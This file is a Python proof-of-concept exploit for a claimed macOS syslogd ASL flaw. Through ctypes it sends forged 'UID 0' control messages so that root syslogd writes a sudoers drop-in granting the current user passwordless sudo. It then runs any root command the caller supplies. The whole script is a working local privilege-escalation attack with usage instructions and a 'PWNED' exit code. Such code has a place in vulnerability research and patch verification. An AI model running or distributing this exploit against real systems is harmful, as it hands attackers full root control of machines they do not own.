#!/usr/bin/env python3
"""CVE-2026-113929 — pure-Python (ctypes) PoC: macOS syslogd ASL UID spoofing -> root.

No C compiler needed. Runs as the local unprivileged user (e.g. uid 501),
forges `UID 0` + `ASLOption control` in an ASL query to `com.apple.system.logger`,
has root syslogd write a temporary sudoers drop-in for the current user, then
runs a root command through `sudo -n` and removes the drop-in first thing.

Usage:
    python3 poc_ctypes.py ['root command']   # default: id -u; id; whoami; echo AVRE-PY-ROOT-OK

Exit codes: 0 PWNED (root output seen), 1 FAIL, 2 usage/environment.
Tested on macOS 27.2.1 26B131 (xnu-13432.41.4~25, arm64), Python 3.9.6.
"""
import ctypes
import os
import pwd
import subprocess
import sys
import time

TARGET = "/etc/sudoers.d/avre_py"   # no '.' in the name, or sudo skips it
TASK_BOOTSTRAP_PORT = 4
VM_FLAGS_ANYWHERE = 1

libc = ctypes.CDLL(None)
libc.mach_task_self_.restype = ctypes.c_uint32
libc.task_get_special_port.argtypes = [ctypes.c_uint32, ctypes.c_int, ctypes.POINTER(ctypes.c_uint32)]
libc.task_get_special_port.restype = ctypes.c_int
libc.bootstrap_look_up.argtypes = [ctypes.c_uint32, ctypes.c_char_p, ctypes.POINTER(ctypes.c_uint32)]
libc.bootstrap_look_up.restype = ctypes.c_int
libc.vm_allocate.argtypes = [ctypes.c_uint32, ctypes.POINTER(ctypes.c_uint64), ctypes.c_uint64, ctypes.c_int]
libc.vm_allocate.restype = ctypes.c_int
_asl_fn = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_uint32, ctypes.c_void_p, ctypes.c_uint32)
libc.vm_deallocate.argtypes = [ctypes.c_uint32, ctypes.c_uint64, ctypes.c_uint64]
libc.vm_deallocate.restype = ctypes.c_int


def mach_task_self() -> int:
    return ctypes.c_uint32.in_dll(libc, "mach_task_self_").value


def bootstrap_port(task: int) -> int:
    bp = ctypes.c_uint32(0)
    kr = libc.task_get_special_port(task, TASK_BOOTSTRAP_PORT, ctypes.byref(bp))
    if kr != 0 or bp.value == 0:
        raise RuntimeError(f"task_get_special_port(TASK_BOOTSTRAP_PORT) kr={kr} bp={bp.value:#x}")
    return bp.value


def lookup_service(bootstrap: int, name: bytes = b"com.apple.system.logger") -> int:
    sp = ctypes.c_uint32(0)
    kr = libc.bootstrap_look_up(bootstrap, name, ctypes.byref(sp))
    if kr != 0 or sp.value == 0:
        raise RuntimeError(f"bootstrap_look_up({name!r}) kr={kr}")
    return sp.value


def send_asl(task: int, service: int, text: str) -> int:
    raw = text.encode("utf-8") + b"\x00"
    addr = ctypes.c_uint64(0)
    kr = libc.vm_allocate(task, ctypes.byref(addr), len(raw), VM_FLAGS_ANYWHERE)
    if kr != 0:
        raise RuntimeError(f"vm_allocate kr={kr}")
    ctypes.memmove(addr.value, raw, len(raw))
    fn = _asl_fn(("_asl_server_message", libc))
    kr = fn(service, addr.value, len(raw))
    return kr


def escape_payload(s: str) -> str:
    # same escaping as the C PoC: space -> two backslashes + space, [ -> \[, ] -> \]
    out = []
    for ch in s:
        if ch == " ":
            out.append("\\\\ ")
        elif ch == "[":
            out.append("\\[")
        elif ch == "]":
            out.append("\\]")
        else:
            out.append(ch)
    return "".join(out)


def main() -> int:
    rootcmd = sys.argv[1] if len(sys.argv) > 1 else "id -u; id; whoami; echo AVRE-PY-ROOT-OK"
    if os.getuid() == 0:
        print("run me as a normal user", file=sys.stderr)
        return 2
    user = pwd.getpwuid(os.getuid()).pw_name
    pid = str(os.getpid())
    task = mach_task_self()
    bootstrap = bootstrap_port(task)
    service = lookup_service(bootstrap)

    payload = escape_payload(f"{user} ALL=(ALL) NOPASSWD: ALL")
    send_asl(task, service,
             f"Q [= UID 0] [= ASLOption control] "
             f"[= Message @ {pid} define ? [= Sender {pid}\\] file {TARGET} format={payload} mode=0440]")
    send_asl(task, service, f"[Level 5] [Sender {pid}] [Message go]")
    time.sleep(1)
    send_asl(task, service, f"Q [= UID 0] [= ASLOption control] [= Message @ {pid} enable 0]")

    shellcmd = f"rm -f {TARGET}; {rootcmd}"
    p = subprocess.run(["/usr/bin/sudo", "-n", "/bin/sh", "-c", shellcmd])
    return p.returncode


if __name__ == "__main__":
    sys.exit(main())
